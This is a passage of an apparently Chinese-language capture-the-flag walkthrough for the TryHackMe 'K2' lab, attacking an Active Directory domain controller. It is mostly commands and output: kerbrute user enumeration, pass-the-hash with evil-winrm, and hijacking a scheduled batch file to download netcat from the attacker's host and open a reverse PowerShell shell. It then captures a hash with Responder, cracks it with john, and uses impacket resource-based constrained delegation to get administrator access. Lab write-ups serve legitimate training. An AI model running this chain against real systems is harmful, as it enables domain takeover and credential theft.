|   DNS-SD-TCP:
|     _services
|     _dns-sd
|     _udp
|     local
|     root-servers
|     nstld
|_    verisign-grs
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-02-18 06:17:15Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: k2.thm0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: k2.thm0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=K2RootDC.k2.thm
| Not valid before: 2025-02-17T05:55:14
|_Not valid after:  2025-08-19T05:55:14
|_ssl-date: 2025-02-18T06:19:01+00:00; 0s from scanner time.
| rdp-ntlm-info:
|   Target_Name: K2
|   NetBIOS_Domain_Name: K2
|   NetBIOS_Computer_Name: K2ROOTDC
|   DNS_Domain_Name: k2.thm
|   DNS_Computer_Name: K2RootDC.k2.thm
|   DNS_Tree_Name: k2.thm
|   Product_Version: 10.0.17763
|_  System_Time: 2025-02-18T06:18:22+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49668/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc         Microsoft Windows RPC
49678/tcp open  msrpc         Microsoft Windows RPC
49683/tcp open  msrpc         Microsoft Windows RPC
49711/tcp open  msrpc         Microsoft Windows RPC
49797/tcp open  msrpc         Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port53-TCP:V=7.95%I=7%D=2/18%Time=67B425F9%P=x86_64-pc-linux-gnu%r(DNS-
SF:SD-TCP,7B,"\0y\0\0\x80\x83\0\x01\0\0\0\x01\0\0\t_services\x07_dns-sd\x0
SF:4_udp\x05local\0\0\x0c\0\x01\0\0\x06\0\x01\0\0\xb2\x93\0@\x01a\x0croot-
SF:servers\x03net\0\x05nstld\x0cverisign-grs\x03com\0x\xb3a\x05\0\0\x07\x0
SF:8\0\0\x03\x84\0\t:\x80\0\x01Q\x80");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Windows Server 2019 (97%), Microsoft Windows 10 1903 - 21H1 (91%)
No exact OS matches for host (test conditions non-ideal).
Service Info: Host: K2ROOTDC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2025-02-18T06:18:25
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 129.67 seconds

$ echo 'r.bud\nj.bold\nj.smith' > user.dir
$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.10.16.42     k2.thm K2Server.k2.thm K2RootDC.k2.thm
...

$ ./kerbrute_linux_amd64 userenum --dc K2RootDC.k2.thm -d k2.thm ~/user.dir

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 02/18/25 - Ronnie Flathers @ropnop

2025/02/18 01:28:17 >  Using KDC(s):
2025/02/18 01:28:17 >   K2RootDC.k2.thm:88

2025/02/18 01:28:17 >  [+] VALID USERNAME:       j.smith@k2.thm
2025/02/18 01:28:17 >  Done! Tested 3 usernames (1 valid) in 0.469 seconds

$ evil-winrm -i k2.thm -u 'j.smith' -H '9545b61858c043477c350ae86c37b32f'
*Evil-WinRM* PS C:\Users\j.smith\Documents> whoami
k2\j.smith

*Evil-WinRM* PS C:\Users> dir


    Directory: C:\Users


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        2/18/2025   6:05 AM                Administrator
d-----        2/18/2025   6:50 AM                j.smith
d-----        5/30/2023   1:31 AM                o.armstrong
d-r---       12/12/2018   7:45 AM                Public

*Evil-WinRM* PS C:\Scripts> type backup.bat
copy C:\Users\o.armstrong\Desktop\notes.txt C:\Users\o.armstrong\Documents\backup_notes.txt

*Evil-WinRM* PS C:\Scripts> icacls C:\Scripts
C:\Scripts K2\j.smith:(F)
           K2\o.armstrong:(F)
           NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
           BUILTIN\Administrators:(I)(OI)(CI)(F)
           BUILTIN\Users:(I)(OI)(CI)(RX)
           BUILTIN\Users:(I)(CI)(AD)
           BUILTIN\Users:(I)(CI)(WD)
           CREATOR OWNER:(I)(OI)(CI)(IO)(F)

Successfully processed 1 files; Failed processing 0 files

*Evil-WinRM* PS C:\Scripts> rm backup.bat
*Evil-WinRM* PS C:\Scripts> echo 'copy C:\Usero.armstrong\Desktop\notes.txt C:\Scripts\note.txt' > backup.bat
*Evil-WinRM* PS C:\Scripts> Set-Content -Path "C:\Scripts\backup.bat" -Value 'copy C:\Users\o.armstrong\Desktop\notes.txt C:\Scripts\notes.txt'
*Evil-WinRM* PS C:\Scripts> icacls "C:\Scripts\backup.bat" /grant o.armstrong:F
processed file: C:\Scripts\backup.bat
Successfully processed 1 files; Failed processing 0 files
*Evil-WinRM* PS C:\Scripts> dir


    Directory: C:\Scripts


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        2/18/2025   6:43 AM             66 backup.bat
-a----        5/30/2023   1:35 AM            136 notes.txt

*Evil-WinRM* PS C:\Scripts> type notes.txt
Things to check:


1. Check on the IT Website hosted on the Linux Server. Is it vulnerable?
2. Enforce the password policy on everyone!

*Evil-WinRM* PS C:\Scripts> powershell.exe -Command "Invoke-WebRequest -Uri http://10.8.33.86:80/nc64.exe -OutFile nc.exe"
*Evil-WinRM* PS C:\Scripts> Set-Content -Path "C:\Scripts\backup.bat" -Value 'C:\Scripts\.\nc.exe 10.8.33.86 4444 -e powershell'
$ nc -lnvp 4444
listening on [any] 4444 ...
connect to [10.8.33.86] from (UNKNOWN) [10.10.16.42] 50055
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Windows\system32> whoami
k2\o.armstrong


PS C:\Windows\system32> curl file://10.8.33.86/leak
$ sudo responder -I tun0
...
[SMB] NTLMv2-SSP Client   : 10.10.16.42
[SMB] NTLMv2-SSP Username : K2\o.armstrong
[SMB] NTLMv2-SSP Hash     : o.armstrong::K2:6764e798a7480209:E89657DA1BACB6C17D70AB5149B0673B:010100000000000080B0C28AAA81DB01AE45FA58CAE09C82000000000200080046004B005900460001001E00570049004E002D0039003200420051004B00520034004A0037004F00510004003400570049004E002D0039003200420051004B00520034004A0037004F0051002E0046004B00590046002E004C004F00430041004C000300140046004B00590046002E004C004F00430041004C000500140046004B00590046002E004C004F00430041004C000700080080B0C28AAA81DB0106000400020000000800300030000000000000000000000000210000FD0C3DCD09A457A42B1BE259F228EEB71DE7D042EE17C9AD97F98F3FAABCC65C0A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E0038002E00330033002E00380036000000000000000000

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
arMStronG08      (o.armstrong)
1g 0:00:00:01 DONE (2025-02-18 02:32) 0.5208g/s 5220Kp/s 5220Kc/s 5220KC/s arajos770418jara..aquar2
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed.

$ evil-winrm -i k2.thm -u 'o.armstrong' -p 'arMStronG08'
*Evil-WinRM* PS C:\Users\o.armstrong\Documents> whoami
k2\o.armstrong
*Evil-WinRM* PS C:\Users\o.armstrong\Desktop> type user.txt
THM{400002b4b9fa7decb59019364388b8a3}

$ bloodhound-python -u "o.armstrong" -p "arMStronG08" -d k2.thm -v --zip -c All -dc K2RootDC.k2.thm -ns 10.10.16.42
```

![截图 25](assets/025.png)

```text
https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution
```

实质上，我们希望将一台新计算机添加到域中，并使用我们的写入权限

我们将指定此新计算机受信任，以便由 DC 进行委派。

这将允许我们代表管理员请求服务票证并将其转发给 DC，允许我们以管理员身份进行身份验证。

```text
$ impacket-addcomputer -method SAMR -computer-name 'ATTACKERSYSTEM$' -computer-pass 'P@ssw0rd!' -dc-host K2RootDC.k2.thm -domain-netbios k2.thm 'k2.thm/o.armstrong:arMStronG08'
mpacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account ATTACKERSYSTEM$ with password P@ssw0rd!.

$ impacket-rbcd -delegate-from 'ATTACKERSYSTEM$' -delegate-to 'K2RootDC$' -action 'write' 'k2.thm/o.armstrong:arMStronG08'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] ATTACKERSYSTEM$ can now impersonate users on K2RootDC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     ATTACKERSYSTEM$   (S-1-5-21-1966530601-3185510712-10604624-1116)

$ impacket-getST -spn 'cifs/K2RootDC.k2.thm' -impersonate 'administrator' 'k2.thm/attackersystem$:P@ssw0rd!'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating administrator
/usr/share/doc/python3-impacket/examples/getST.py:380: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
  now = datetime.datetime.utcnow()
/usr/share/doc/python3-impacket/examples/getST.py:477: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
  now = datetime.datetime.utcnow() + datetime.timedelta(days=1)
[*] Requesting S4U2self
/usr/share/doc/python3-impacket/examples/getST.py:607: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
  now = datetime.datetime.utcnow()
/usr/share/doc/python3-impacket/examples/getST.py:659: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
  now = datetime.datetime.utcnow() + datetime.timedelta(days=1)
[*] Requesting S4U2Proxy
[*] Saving ticket in administrator@cifs_K2RootDC.k2.thm@K2.THM.ccache

$ export KRB5CCNAME=./administrator@cifs_K2RootDC.k2.thm@K2.THM.ccache
$ impacket-wmiexec -k -no-pass Administrator@K2RootDC.k2.thm
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
k2\administrator

C:\Users\Administrator\Desktop>type root.txt
THM{2000099729df1a4ec18bc0346d36b5ba}
```

原页链接（显示文字与地址不同）

```text
file://%3f/Volume%7b19127295-0000-0000-0000-100000000000%7d/
file://%3f/GLOBALROOT/Device/HarddiskVolumeShadowCopy1
```
